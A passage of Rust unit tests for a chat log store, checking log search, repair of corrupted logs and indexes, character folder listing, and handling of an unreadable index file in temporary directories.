        let needle = crate::logsearch::Needle::new("two");
        assert_eq!(s.search_day("Me", "bob", 0, &needle, usize::MAX).unwrap().len(), 1);
        fs::remove_dir_all(root).unwrap();
    }

    #[test]
    fn fix_keeps_the_records_after_the_damage() {
        let root = tmp("fix-resync");
        let s = store(&root);
        for (t, text) in [(10, "one"), (11, "two"), (DAY + 10, "three"), (DAY + 11, "four")] {
            s.append("Me", "bob", "Bob", &rec(t, 0, "Bob", text)).unwrap();
        }
        let log = root.join("Me/logs/bob");
        let mut data = fs::read(&log).unwrap();
        let first = rec(10, 0, "Bob", "one").encode().unwrap().len();
        data.splice(first..first, [7u8; 9]);
        fs::write(&log, data).unwrap();
        s.fix("Me").unwrap();
        let all: Vec<_> = [0, 1].into_iter().flat_map(|d| s.read_day("Me", "bob", d).unwrap()).map(|r| r.text).collect();
        assert_eq!(all, ["one", "two", "three", "four"]);
        fs::remove_dir_all(root).unwrap();
    }

    #[test]
    fn characters_skip_horizon_global_folder() {
        let root = tmp("chars");
        for d in ["Alice", "_", ".hidden"] {
            fs::create_dir_all(root.join(d)).unwrap();
        }
        fs::write(root.join("settings"), "{}").unwrap();
        assert_eq!(store(&root).characters().unwrap(), vec!["Alice".to_string()]);
        fs::remove_dir_all(root).unwrap();
    }

    #[test]
    fn stray_bytes_at_the_index_end_are_cut_before_the_next_entry() {
        let root = tmp("idxstray");
        let l = store(&root);
        let d = |n: u32| 1_000_000 + n * DAY;
        l.append("A", "#x", "x", &rec(d(0), 0, "a", "day0")).unwrap();
        let idx = root.join("A/logs/#x.idx");
        let mut b = fs::read(&idx).unwrap();
        b.extend_from_slice(&[1, 2, 3]);
        fs::write(&idx, &b).unwrap();
        l.append("A", "#x", "x", &rec(d(1), 0, "a", "day1")).unwrap();
        let days = l.index("A", "#x").unwrap().unwrap().days;
        assert_eq!(days.len(), 2);
        assert_eq!(l.read_day("A", "#x", days[1].0).unwrap()[0].text, "day1");
        fs::remove_dir_all(root).unwrap();
    }

    #[cfg(unix)]
    #[test]
    fn an_index_that_cant_be_read_isnt_replaced() {
        use std::os::unix::fs::PermissionsExt;
        let root = tmp("index-unread");
        let store = LogStore::new(&root);
        store.append("Me", "bob", "Bob", &rec(86400, 0, "Bob", "day 1")).unwrap();
        let idx = root.join("Me/logs/bob.idx");
        let old = fs::read(&idx).unwrap();
        fs::set_permissions(&idx, fs::Permissions::from_mode(0o200)).unwrap();
        if fs::read(&idx).is_err() {
            assert!(store.append("Me", "bob", "Bob", &rec(4 * 86400, 0, "Bob", "day 4")).is_err());
        }
        fs::set_permissions(&idx, fs::Permissions::from_mode(0o600)).unwrap();
        assert!(fs::read(&idx).unwrap().starts_with(&old));
        let _ = fs::remove_dir_all(root);
    }
}
